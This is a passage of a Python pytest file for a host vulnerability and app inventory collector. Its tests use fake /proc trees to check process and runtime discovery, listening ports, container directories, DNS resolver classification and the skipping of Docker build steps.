    m = Metrics()
    app_vulns.emit_runtimes(m, [("24.22.3", "", [], ["node main"]), ("26.15.0", "0a1b2c3d4e5f", ["permission"], ["node a", "node b"])])
    procs = [
        {"pid": 1, "runtime": "node", "exe": "/usr/bin/node", "cwd": "/srv/api", "argv": ["node", "dist/main.js"], "container": "", "ports": [("tcp", 3000, "all")], "jars": []},
        {"pid": 2, "runtime": "node", "exe": "/usr/bin/node", "cwd": "/srv/api", "argv": ["node", "dist/main.js"], "container": "", "ports": [("tcp", 3000, "all")], "jars": []},
        {"pid": 3, "runtime": "", "exe": "/ko-app/tides", "cwd": "/", "argv": ["/ko-app/tides"], "container": "0a1b2c3d4e5f", "ports": [("tcp", 8080, "all")], "jars": []},
    ]
    app_vulns.emit_app_processes(m, procs, 0.004)
    out = m.render()
    assert 'axioryn_runtime{container_id="",flags="",programs="node main",runtime="node",version="24.22.3"} 1' in out
    assert 'axioryn_runtime{container_id="0a1b2c3d4e5f",flags="permission",programs="node a|node b",runtime="node",version="26.15.0"} 1' in out
    assert out.count("axioryn_app_process{") == 2  # the two workers of one app are one row
    assert 'axioryn_app_process{container_id="",dir="/srv/api",exe_dir="",program="node main",runtime="node"} 1' in out
    assert 'axioryn_app_listen{bind="all",container_id="0a1b2c3d4e5f",port="8080",program="tides",proto="tcp",runtime="native"} 1' in out
    assert "axioryn_app_facts_seconds 0.004" in out


def test_node_runtimes_name_their_programs(tmp_path):
    def proc(n, argv, container=""):
        d = tmp_path / str(n)
        d.mkdir()
        return {"pid": n, "base": str(d), "runtime": "node", "exe": "/home/u/.nvm/versions/node/v24.6.0/bin/node",
                "cwd": "/srv", "argv": argv, "container": container, "ports": [], "jars": []}
    procs = [proc(1, ["node", "/srv/b.js"]), proc(2, ["node", "/srv/a.js"]), proc(3, ["node", "/srv/a.js"]),
             proc(4, ["node", "/srv/c.js"], "0a1b2c3d4e5f")] + [proc(10 + i, ["node", "/srv/w%d.js" % i]) for i in range(7)]
    found = app_vulns.node_runtimes({}, procs)
    assert found[0][:3] == ("24.6.0", "", [])
    assert found[0][3] == ["node a", "node b", "node w0", "node w1", "node w2"]  # sorted, unique, at most 5
    assert found[1] == ("24.6.0", "0a1b2c3d4e5f", [], ["node c"])
    assert found[0][3][0] == app_vulns.program(procs[1])[:60]


def test_runtime_of_and_program():
    assert [app_vulns.runtime_of(x) for x in ("/usr/bin/node", "/srv/.venv/bin/python3.11", "/usr/bin/java", "/opt/app/erts-14/bin/beam.smp", "/usr/sbin/php-fpm8.2", "/opt/x/tides")] == \
        ["node", "python", "java", "erlang", "php", ""]
    p = lambda exe, argv: {"runtime": app_vulns.runtime_of(exe), "exe": exe, "argv": argv}  # noqa: E731
    assert app_vulns.program(p("/usr/bin/java", ["java", "-Xmx1g", "-jar", "/srv/app/app.jar"])) == "java app.jar"
    assert app_vulns.program(p("/usr/bin/java", ["java", "-cp", "lib/*", "com.example.Main"])) == "java Main"
    assert app_vulns.program(p("/usr/bin/python3", ["python3", "-m", "uvicorn", "main:app"])) == "python3 -m uvicorn"
    assert app_vulns.program(p("/ko-app/tides", ["/ko-app/tides", "serve"])) == "tides"


def test_usage_in_other_languages(tmp_path):
    py, jv, go = "/srv/app/api", "/srv/app/svc", "/srv/tools"
    procs = [
        {"pid": 5, "runtime": "python", "exe": "/srv/app/api/.venv/bin/python3", "cwd": "/", "argv": ["python3", "-m", "uvicorn"], "container": "", "jars": []},
        {"pid": 6, "runtime": "java", "exe": "/usr/bin/java", "cwd": "/", "argv": ["java", "-jar", "x.jar"], "container": "", "jars": ["/srv/app/svc/lib/log4j-core-2.14.jar"]},
        {"pid": 7, "runtime": "", "exe": "/ko-app/tides", "cwd": "/srv/tools", "argv": ["/ko-app/tides"], "container": "0a1b2c3d4e5f", "jars": []},
    ]
    u = lambda lock, eco, containers=None: app_vulns.usage_of("/srv/app", lock, eco, procs, containers or {})  # noqa: E731
    assert u("api/requirements.txt", "PyPI") == ("server", "python3 -m uvicorn runs from api/ (pid 5)")
    assert u("svc/lib/log4j-core-2.14.jar", "Maven")[0] == "server" and "log4j-core-2.14.jar open" in u("svc/lib/log4j-core-2.14.jar", "Maven")[1]
    assert u("svc/pom.xml", "Maven")[0] == "server"  # a JVM has a jar of the project open
    usage, why = app_vulns.usage_of(go, "go.mod", "Go", procs, {})
    assert usage == "idle" and "no running process" in why  # pid 7 is in a container, not this checkout
    usage, why = app_vulns.usage_of(go, "go.mod", "Go", procs, {"0a1b2c3d4e5f": {"name": "tides-api-1", "workdir": "/srv/tools"}})
    assert usage == "idle" and "container tides-api-1" in why
    rows = [{"package": "x", "ecosystem": "crates.io", "where": "Cargo.lock"}, {"package": "y", "ecosystem": ""}]
    app_vulns.annotate("dir", "/src", rows, [])
    assert [r["usage"] for r in rows] == ["idle", "unknown"]
    rows = [{"package": "vite", "ecosystem": "npm"}]
    app_vulns.annotate("container", "checkmate-server-1:/app", rows, [])
    assert rows[0]["usage"] == "server" and "checkmate-server-1:/app" in rows[0]["why"]


def test_container_app_dirs(tmp_path):
    base = tmp_path / "proc" / "42"
    for d in ("app/node_modules", "ko-app", "usr/local/lib/python3.12/site-packages", "opt/svc/lib", "data", "redis/bin"):
        (base / "root" / d).mkdir(parents=True)
    procs = [
        {"pid": 42, "base": str(base), "runtime": "node", "exe": "/usr/local/bin/node", "cwd": "/app", "argv": ["node"], "container": "c1", "jars": []},
        {"pid": 43, "base": str(base), "runtime": "node", "exe": "/usr/local/bin/node", "cwd": "/app/node_modules", "argv": ["node"], "container": "c1", "jars": []},
        {"pid": 44, "base": str(base), "runtime": "", "exe": "/ko-app/tides", "cwd": "/", "argv": ["tides"], "container": "c2", "jars": []},
        {"pid": 45, "base": str(base), "runtime": "python", "exe": "/usr/local/bin/python3.12", "cwd": "/", "argv": ["python3.12"], "container": "c3", "jars": []},
        {"pid": 46, "base": str(base), "runtime": "java", "exe": "/opt/java/bin/java", "cwd": "/", "argv": ["java"], "container": "c4", "jars": ["/opt/svc/lib/a.jar"]},
        {"pid": 47, "base": str(base), "runtime": "node", "exe": "/usr/bin/node", "cwd": "/srv", "argv": ["node"], "container": "", "jars": []},
        # a compiled program: its own directory, not its working directory (redis keeps its data there)
        {"pid": 48, "base": str(base), "runtime": "", "exe": "/redis/bin/redis-server", "cwd": "/data", "argv": ["redis-server"], "container": "c5", "jars": []},
    ]
    dirs = app_vulns.container_dirs(procs, {"c1": {"name": "web-1"}})
    root = str(base) + "/root"
    assert dirs == {"web-1:/app": root + "/app", "c2:/ko-app": root + "/ko-app",
                    "c3:/usr/local/lib/python3.12/site-packages": root + "/usr/local/lib/python3.12/site-packages",
                    "c4:/opt/svc/lib": root + "/opt/svc/lib", "c5:/redis/bin": root + "/redis/bin"}
    assert app_vulns.targets({"paths": []}, 0, exes=[], images=[], containers=dirs)[0] == ("container", "c2:/ko-app")
    assert app_vulns.command({"server": "s"}, "container", root + "/app")[1] == "rootfs"


def test_node_listening_ports_and_flags(tmp_path):
    proc = tmp_path / "7"
    (proc / "fd").mkdir(parents=True)
    (proc / "net").mkdir()
    (proc / "cmdline").write_bytes(b"node\0--inspect=127.0.0.1:9229\0--experimental-permission\0dist/main.js\0")
    head = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
    row = lambda addr, port, st, ino: "   0: %s:%04X 00000000:0000 %s 00000000:00000000 00:00000000 00000000  1000        0 %s 1\n" % (addr, port, st, ino)  # noqa: E731
    (proc / "net" / "tcp").write_text(head + row("00000000", 3000, "0A", "111") + row("0100007F", 9229, "0A", "222")
                                      + row("00000000", 5432, "0A", "999") + row("0A00000A", 3000, "01", "111"))
    (proc / "net" / "tcp6").write_text(head)
    try:
        os.symlink("socket:[111]", str(proc / "fd" / "20"))
        os.symlink("socket:[222]", str(proc / "fd" / "21"))
    except (OSError, NotImplementedError):
        return
    assert app_vulns.listening(str(proc)) == [("tcp", 3000, "all"), ("tcp", 9229, "local")]  # 5432: another process's
    assert app_vulns.node_flags(["node", "--inspect=127.0.0.1:9229", "--experimental-permission", "dist/main.js"]) == ["permission", "inspect"]


def test_dns_resolvers(tmp_path):
    def setup(files):
        root = tmp_path / str(len(list(tmp_path.iterdir())))
        for rel, text in files.items():
            p = root / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text)
        return str(root)

    # Ubuntu on EC2: systemd-resolved's stub, forwarding to the VPC's .2 address from AWS's DHCP
    aws = setup({"etc/resolv.conf": "nameserver 127.0.0.53\noptions edns0\nsearch ap-southeast-1.compute.internal\n",
                 "run/systemd/resolve/resolv.conf": "nameserver 172.31.0.2\nsearch ap-southeast-1.compute.internal\n"})
    assert hs.dns_resolvers(aws) == [("172.31.0.2", "aws_vpc")]
    assert hs.dns_resolvers(setup({"etc/resolv.conf": "nameserver 169.254.169.253\n"})) == [("169.254.169.253", "aws_vpc")]
    # a .2 address without AWS's search domain is not taken for AWS's resolver
    assert hs.dns_resolvers(setup({"etc/resolv.conf": "nameserver 10.1.0.2\nsearch corp.example\n"})) == [("10.1.0.2", "private")]
    # Docker told to use another server: containers ask it
    docker = setup({"etc/resolv.conf": "nameserver 169.254.169.253\n", "etc/docker/daemon.json": '{"dns": ["8.8.8.8"]}'})
    assert hs.dns_resolvers(docker) == [("169.254.169.253", "aws_vpc"), ("8.8.8.8", "public")]
    assert hs.dns_resolvers(setup({"etc/resolv.conf": "nameserver 127.0.0.1\n"})) == [("127.0.0.1", "local")]
    assert hs.dns_resolvers(setup({})) == []


def test_app_facts_next_app_router(tmp_path):
    pages = tmp_path / "pages-app"
    (pages / ".next" / "server" / "pages").mkdir(parents=True)
    assert app_vulns.app_facts(str(pages)) == {"rsc": False}  # Pages Router only: no manifest
    (pages / ".next" / "server" / "app-paths-manifest.json").write_text("{}")
    assert app_vulns.app_facts(str(pages)) == {"rsc": False}
    mono = tmp_path / "mono"
    (mono / "apps" / "web" / ".next" / "server").mkdir(parents=True)
    (mono / "apps" / "web" / ".next" / "server" / "app-paths-manifest.json").write_text('{"/page": "app/page.js"}')
    assert app_vulns.app_facts(str(mono)) == {"rsc": True}
    assert app_vulns.app_facts(str(tmp_path / "nothing")) == {}


def test_container_of_and_same_file(tmp_path):
    """container_of runs (it once called an undefined same_file and failed every vulns run)."""
    root = tmp_path / "proc1"
    root.mkdir()
    (root / "cgroup").write_text("0::/system.slice/docker-" + "ab" * 32 + ".scope\n")
    os.symlink(str(tmp_path), str(root / "root"))  # not the host's root: a container
    assert app_vulns.container_of(str(root)) == "ab" * 6
    assert app_vulns.same_file("/", "/")
    assert not app_vulns.same_file(str(tmp_path), "/")
    assert app_vulns.container_of(str(tmp_path / "missing")) == "?"


def test_app_processes_leave_out_image_builds(tmp_path):
    """A docker build running during the scan is not an app: it was reported as container "?"."""
    build = "127.0.0.1\tlocalhost buildkitsandbox\n::1\tlocalhost ip6-localhost ip6-loopback\n"
    plain = "127.0.0.1\tlocalhost\n"

    def proc(pid, cgroup, hosts):
        base, root = tmp_path / "proc" / str(pid), tmp_path / ("root%d" % pid)
        (root / "etc").mkdir(parents=True)
        (root / "etc" / "hosts").write_text(hosts)
        base.mkdir(parents=True)
        (base / "cgroup").write_text("0::" + cgroup + "\n")
        (base / "cmdline").write_bytes(b"node\0server.js\0")
        os.symlink("/usr/local/bin/node", str(base / "exe"))
        os.symlink("/app", str(base / "cwd"))
        os.symlink(str(root), str(base / "root"))

    step = "k3v9x2m4q8w7e6r5t1y0u2i3o"  # BuildKit's own id: not a container's
    proc(1, "/system.slice/docker-" + step + ".scope", build)
    proc(2, "/docker/buildkit/" + step, plain)
    proc(3, "/system.slice/docker-" + "ab" * 32 + ".scope", plain)
    proc(4, "/system.slice/docker-" + "cd" * 32 + ".scope", build)  # a container cannot hide itself with its hosts file
    proc(5, "/some/other/runtime", plain)  # an unknown kind of container is still scanned
    found = {p["pid"]: p["container"] for p in app_vulns.app_processes(str(tmp_path / "proc"))}
    assert found == {3: "ab" * 6, 4: "cd" * 6, 5: "?"}
    assert not app_vulns.build_step(str(tmp_path / "missing"))


@pytest.mark.skipif(not os.path.isdir("/proc/self"), reason="needs Linux /proc")
def test_app_processes_on_this_host():
    """The real walk of /proc finishes (the whole vulns collector stops if it raises)."""
    assert isinstance(app_vulns.app_processes(), list)
    assert isinstance(app_vulns.running_exes(), list)
